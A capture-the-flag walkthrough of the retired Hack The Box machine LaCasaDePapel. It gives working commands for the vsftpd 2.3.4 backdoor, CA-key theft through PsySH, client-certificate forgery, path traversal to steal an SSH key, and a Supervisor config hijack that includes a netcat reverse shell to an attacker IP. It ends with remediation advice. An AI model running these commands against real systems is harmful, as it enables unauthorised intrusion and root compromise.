# Hack The Box — LaCasaDePapel

**Platform:** Hack The Box
**Difficulty:** Easy
**OS:** Linux
**Target IP:** 10.10.10.131
**Skills:** vsftpd 2.3.4 trojaned-source backdoor (CVE-2011-2523), PsySH PHP debug-shell object introspection, mutual-TLS client-certificate forgery from a leaked CA private key, path traversal / LFI for SSH key theft, Supervisor process-manager config-file hijacking
**Status:** Retired — safe to publish per HTB policy
**Redaction note:** Flag contents are replaced with `[REDACTED]` below; the method used to obtain them is left fully intact and reproducible.

## Summary
LaCasaDePapel layers several distinct but individually well-documented techniques: a famous historical FTP backdoor gives a restricted PHP debug shell rather than a normal OS shell, which has to be worked around through the shell's own introspection commands rather than direct command execution. From there, a leaked certificate-authority private key is used to legitimately forge a client certificate, unlocking a private HTTPS application whose download feature has a path traversal bug — used to steal a user's SSH private key directly. Root comes from being able to overwrite the configuration file for a Supervisor-managed background process, letting any sudo-permitted restart of that process spawn an attacker-controlled command instead of the intended script.

## Enumeration

### Nmap
| Port | Service |
|------|---------|
| 21 | FTP (vsftpd 2.3.4) |
| 22 | SSH |
| 80 | Node.js / Express |
| 443 | Node.js / Express (TLS) |

The hostname `lacasadepapel.htb` is added to `/etc/hosts`.

### Web enumeration
Port 80 displays a QR code; scanning it produces a six-digit numeric token. This looks like it should matter (an OTP/2FA-style value), but turns out to be a deliberate red herring with no further use anywhere else on the box. Port 443 refuses to load at all, responding instead with: *"Sorry, but you need to provide a client certificate to continue"* — indicating the application requires **mutual TLS (mTLS)**, where the client must present its own certificate, signed by a CA the server trusts, before the server will respond to anything else.

## Initial Access

**Technique 1: vsftpd 2.3.4 trojaned-source backdoor (CVE-2011-2523)**

The FTP banner directly identifies **vsftpd 2.3.4** — a version with a well-known history: between June 30 and July 3, 2011, the official `vsftpd-2.3.4.tar.gz` source archive hosted on the project's master distribution site was **replaced by an unknown attacker with a modified build containing a backdoor**, not a vulnerability in the legitimate code itself. The trigger condition is almost comedic in its simplicity: if a client supplies a username containing the exact substring `:)`, the backdoored binary interprets this as a signal to open a listening shell on **TCP port 6200** — a port that doesn't appear in a default Nmap scan unless specifically checked for, since it's only opened as a side effect of the trigger condition being met.

```bash
nc 10.10.10.131 21
USER lord:)
```
Followed by a direct connection to the now-open backdoor port:
```bash
rlwrap nc 10.10.10.131 6200
```
Rather than a plain OS shell, the resulting banner identifies **PsySH** (`Psy Shell v0.9.9`) — a PHP runtime REPL/debugger normally used by PHP developers for interactive debugging. This is a deliberate hardening choice by the box author (constraining what the "shell" obtained from the backdoor can actually do): direct calls to `exec()`/`system()` are disabled (almost certainly via PHP's `disable_functions` directive in `php.ini`), so the straightforward path to OS command execution is blocked.

Working within PsySH's own feature set instead — using its `help`/`ls` introspection commands to discover available functions and variables — file enumeration is still possible via PHP's native filesystem functions, which aren't blocked the same way shell-execution functions are:
```php
scandir(".")
```
Enumerating `/home` reveals several usernames (`berlin`, `dali`, `nairobi`, `oslo`, `professor`), and checking PsySH's own defined variables with `ls` surfaces a variable named `$tokyo`:
```php
show $tokyo
```
Its `sign()` method references a private key path: `/home/nairobi/ca.key`. Reading this file directly (again via a native PHP function rather than a shell command) confirms it's the **certificate authority private key** the HTTPS service's mTLS requirement is built around:
```php
file_get_contents('/home/nairobi/ca.key');
```

**Technique 2: Forging a trusted client certificate from the leaked CA key**

Having the CA's own private key means a fully legitimate, properly-signed client certificate can be generated — not a vulnerability bypass, but the intended cryptographic trust relationship working exactly as designed, just with a key that was never supposed to be attacker-accessible:
```bash
openssl req -new -key ca.key -out server.csr
openssl x509 -req -days 365 -in server.csr -signkey ca.key -out server.crt
openssl pkcs12 -export -in server.crt -inkey ca.key -out server.p12
```
The resulting `.p12` bundle is imported into a browser's certificate store (Firefox: *Certificate Manager → Your Certificates → Import*), after which revisiting port 443 presents the browser's certificate for the mTLS handshake and the private application loads successfully — a landing page offering downloads for "Season 1" and "Season 2" episode archives.

**Technique 3: Path traversal in the file-download parameter → SSH private key theft**

The download links use a `path` parameter whose value is base64-encoded:
```
https://lacasadepapel.htb/file/U0VBU09OLTEvMDEuYXZp
```
decodes to `SEASON-1/01.avi` — confirming the parameter is a literal file path passed to the server's file-serving logic. Testing for traversal by walking upward:
```
https://lacasadepapel.htb/?path=../
```
confirms the application is running from (and reachable to traverse out of) `berlin`'s home directory. A direct attempt to grab `berlin`'s own SSH key fails (likely due to file permissions preventing the server process from reading it), but applying the same technique to a different user succeeds:
```
path = ../.ssh/id_rsa   →  base64  →  Li4vLnNzaC9pZF9yc2E=
```
```
https://lacasadepapel.htb/file/Li4vLnNzaC9pZF9yc2E=
```
This retrieves a readable SSH private key for **`professor`**, used directly to authenticate:
```bash
ssh professor@lacasadepapel.htb -i id_rsa
```
The user flag itself sits in `berlin`'s home directory and still isn't directly readable as `professor`, but the same path-traversal/LFI primitive is reused one more time to pull it out through the web application rather than needing filesystem permission on the SSH session:
```
path = ../user.txt  →  base64  →  Li4vdXNlci50eHQ=
```
```
https://lacasadepapel.htb/file/Li4vdXNlci50eHQ=
```

User flag: `[REDACTED]`

## Privilege Escalation

**Technique: Supervisor process-manager configuration-file hijacking**

`professor`'s home directory contains `memcached.ini` and `memcached.js`. `memcached.js` is readable (showing it's a small Node.js script), but neither file is writable directly. `memcached.ini`'s format and naming convention (`[program:memcached]` with a `command =` directive) identifies it not as application configuration but as a **Supervisor** process-manager config stanza — Supervisor being a tool commonly used to keep a background process (here, `/usr/bin/node /home/professor/memcached.js`) running continuously and restart it automatically, in this case configured to run **as `nobody` but triggerable via `sudo`** by `professor`. Running `pspy` confirms this process does get periodically restarted/re-launched, consistent with Supervisor actively managing it.

The actual permission gap: while `memcached.ini` can't be **edited** in place, the directory containing it allows the file to be **deleted and freely recreated** — a subtly different permission than being directly writable, but one that achieves the same outcome, since Supervisor reads whatever `.ini` file exists at that path the next time it (re)loads or restarts the program, with no integrity check tying the file to anything that was there before:
```bash
rm memcached.ini
```
```ini
[program:memcached]
command = /usr/bin/nc 10.10.14.54 9001 -e /bin/bash
```
```bash
rlwrap nc -lnvp 9001
```
The next time Supervisor restarts the `memcached` program (whether via the existing periodic behavior observed with `pspy`, or a `sudo`-permitted restart command run directly), it executes the replaced config's `command` line instead of the original Node.js script — and since the program was configured to run with elevated privileges via `sudo`, the reverse shell returns as root.

Root flag: `[REDACTED]`

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| vsftpd 2.3.4 trojaned-source backdoor (CVE-2011-2523) | A compromised official source archive shipped a hidden command-execution backdoor triggered by a fixed username pattern | Verify software downloads against known-good checksums/signatures; never run this specific vsftpd build — upgrade to any legitimate, unaffected release |
| Sensitive CA private key readable by a restricted PHP debug shell | `ca.key` was stored with permissions allowing the backdoor's PHP process to read it | Store CA private keys with the strictest possible file permissions, isolated from any application or debug-tool account; rotate immediately if any exposure is suspected |
| Path traversal / LFI in the file-download feature | The `path` parameter was passed directly into a file-read operation with no normalization or restriction to an intended directory | Resolve and canonicalize the requested path, then verify it falls within an explicit allow-listed base directory before serving any file |
| Writable/recreatable Supervisor configuration file | The directory holding a `sudo`-triggerable Supervisor program's config file allowed a lower-privileged user to delete and replace it | Restrict write/delete permissions on the containing directory, not just the file itself; never grant `sudo` to restart a process whose configuration can be altered by the same lower-privileged account |

## Tools Used
- Nmap
- Netcat / rlwrap
- Searchsploit (vsftpd 2.3.4 backdoor reference)
- PsySH (native PHP introspection, used in place of a blocked shell)
- OpenSSL (client certificate generation/PKCS12 packaging)
- Firefox certificate manager
- pspy
